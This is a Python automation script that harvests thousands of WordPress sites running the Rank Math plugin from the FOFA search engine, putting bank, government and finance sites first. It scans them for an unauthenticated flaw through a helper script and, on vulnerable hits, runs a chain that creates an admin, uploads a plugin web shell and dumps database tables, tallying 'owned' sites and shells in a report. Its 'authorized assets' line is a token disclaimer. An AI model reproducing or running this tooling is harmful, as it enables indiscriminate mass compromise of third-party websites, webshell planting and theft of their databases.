#!/usr/bin/env python3
"""One-shot automation: FOFA -> workbench task -> scan -> exploit -> shells/DB.

Pipeline:
  1. FOFA (card keys) pulls WordPress + Rank Math + WP Rocket targets,
     industry buckets (bank/finance/gov/novel/image/movie/source) first.
  2. Optional import into an ARTEX task (task assets).
  3. scan with wp_rm_batch.py (Rank Math updateSchemas unauth probe).
  4. run on every vulnerable hit: admin -> login -> plugin upload -> shell -> DB.
  5. write out/auto_report.json + summary.csv.

Usage:
  FOFA_KEYS=k1,k2 python3 wp_auto_shell.py --total 10000 \
      --proxy socks5h://127.0.0.1:40000 --threads 40 --out out_auto \
      [--task-id 2695] [--phase all|scan|run] [--max-run 200] [--cdp-port 9402]

Without FOFA_KEYS it reads ../fofa-mcp/server.py's env contract unchanged.
Only run against authorized assets.
"""
import argparse
import json
import os
import subprocess
import sys
import time
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
BATCH = os.path.join(HERE, "wp_rm_batch.py")


def load_fofa():
    path = os.path.join(os.path.dirname(ROOT), "fofa-mcp", "server.py")
    path = os.path.abspath(path)
    import importlib.util
    spec = importlib.util.spec_from_file_location("fofa_mcp", path)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def pull_targets(total, per_page, outfile, no_categories=False, preset="wp_rankmath"):
    f = load_fofa()
    # industry buckets first (wp_rankmath_* = every Rank Math site, version gate
    # happens later against the live readme.txt), then the global preset fills up.
    prefixes = [] if no_categories else [preset + "_" + c for c in
               ("bank", "gov", "finance", "novel", "image", "movie", "source")]
    seen, out, stats = set(), [], {}

    def take(preset, cap):
        got = 0
        page = 1
        while got < cap:
            try:
                d = f.search(f.PRESETS[preset], size=per_page, page=page)
            except Exception as e:
                print("[fofa] %s page %s failed: %s" % (preset, page, str(e)[:120]), flush=True)
                break
            time.sleep(2)
            rows = d.get("results") or []
            if not rows:
                break
            for dom in f.host_domains(rows):
                if dom and dom not in seen:
                    seen.add(dom); out.append(dom); got += 1
                    if len(out) >= total:
                        return got
            tot = int(d.get("size") or 0)
            # FOFA hard cap: page * size must stay <= 10000
            if page * per_page >= tot or page * per_page >= 10000:
                break
            page += 1
        return got

    for p in prefixes:
        stats[p] = take(p, total)
    if len(out) < total:
        stats[preset] = take(preset, total - len(out))
    with open(outfile, "w") as fh:
        fh.write("\n".join(out) + "\n")
    print("[fofa] targets=%d %s" % (len(out), stats), flush=True)
    return out


def import_task(task_id, domains):
    if not task_id:
        return
    f = load_fofa()
    ins, errs = f.insert_assets(task_id, domains, timeout=15)
    print("[workbench] task=%s imported=%d errors=%s" % (task_id, ins, errs[:3]), flush=True)


def run_batch(mode, targets, out, args):
    cmd = [sys.executable, BATCH, mode, "--targets", targets, "--out", out,
           "--threads", str(args.threads), "--timeout", str(args.timeout),
           "--retries", str(args.retries)]
    if args.proxy:
        cmd += ["--proxy", args.proxy]
    if args.limit:
        cmd += ["--limit", str(args.limit)]
    if args.no_readme_prefilter:
        cmd += ["--no-readme-prefilter"]
    cmd += ["--resume"]
    if args.cdp_port and mode == "run":
        cmd += ["--cdp-port", str(args.cdp_port), "--max-challenge", str(args.max_challenge)]
    print("[run]", " ".join(cmd[:6]), "...", flush=True)
    subprocess.run(cmd, check=False)


def collect(outdir, statuses):
    hits = []
    for fn in os.listdir(outdir):
        if not fn.endswith(".json"):
            continue
        try:
            d = json.load(open(os.path.join(outdir, fn)))
        except Exception:
            continue
        if d.get("status") in statuses:
            hits.append(d)
    return hits


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--total", type=int, default=10000)
    ap.add_argument("--per-page", type=int, default=1000)
    ap.add_argument("--out", default="out_auto")
    ap.add_argument("--task-id", type=int, default=0)
    ap.add_argument("--phase", choices=["all", "scan", "run"], default="all")
    ap.add_argument("--max-run", type=int, default=200)
    ap.add_argument("--threads", type=int, default=40)
    ap.add_argument("--timeout", type=int, default=6)
    ap.add_argument("--retries", type=int, default=1)
    ap.add_argument("--limit", type=int, default=0)
    ap.add_argument("--proxy", default="socks5h://127.0.0.1:40000")
    ap.add_argument("--cdp-port", type=int, default=0)
    ap.add_argument("--max-challenge", type=int, default=10)
    ap.add_argument("--no-categories", action="store_true")
    ap.add_argument("--no-readme-prefilter", action="store_true",
                    help="disable the readme.txt version gate (>1.0.228 = patched)")
    ap.add_argument("--preset", default="wp_rankmath",
                    choices=["wp_rankmath", "wp_rankmath_rocket"])
    ap.add_argument("--targets", default="")
    a = ap.parse_args()
    os.makedirs(a.out, exist_ok=True)
    tfile = a.targets or os.path.join(a.out, "targets.txt")
    scan_out = os.path.join(a.out, "scan")
    run_out = os.path.join(a.out, "run")
    os.makedirs(scan_out, exist_ok=True)
    os.makedirs(run_out, exist_ok=True)

    if a.phase in ("all", "scan") and not a.targets:
        doms = pull_targets(a.total, a.per_page, tfile, a.no_categories, a.preset)
        import_task(a.task_id, doms)
    if a.phase in ("all", "scan"):
        run_batch("scan", tfile, scan_out, a)
    if a.phase in ("all", "run"):
        vuln = collect(scan_out, {"vulnerable"})
        nog = collect(scan_out, {"vuln_no_gadget"})
        patched = collect(scan_out, {"patched"})
        print("[scan] vulnerable=%d no_gadget=%d patched=%d" % (len(vuln), len(nog), len(patched)), flush=True)
        if vuln:
            hf = os.path.join(a.out, "hits.txt")
            open(hf, "w").write("\n".join(d["domain"] for d in vuln[:a.max_run]) + "\n")
            run_batch("run", hf, run_out, a)
    owned = collect(run_out, {"owned"})
    report = {"ts": int(time.time()), "total_targets": sum(1 for _ in open(tfile)) if os.path.exists(tfile) else 0,
              "vulnerable": len(collect(scan_out, {"vulnerable"})),
              "no_gadget": len(collect(scan_out, {"vuln_no_gadget"})),
              "patched": len(collect(scan_out, {"patched"})),
              "owned": len(owned),
              "shells": [{"domain": d["domain"], "shell": d.get("upload", {}).get("shell"),
                          "admin": d.get("admin"), "db_tables": (d.get("db") or {}).get("tables")}
                         for d in owned]}
    json.dump(report, open(os.path.join(a.out, "auto_report.json"), "w"),
              ensure_ascii=False, indent=2)
    print("[done] owned=%d report=%s" % (len(owned), os.path.join(a.out, "auto_report.json")))


if __name__ == "__main__":
    main()
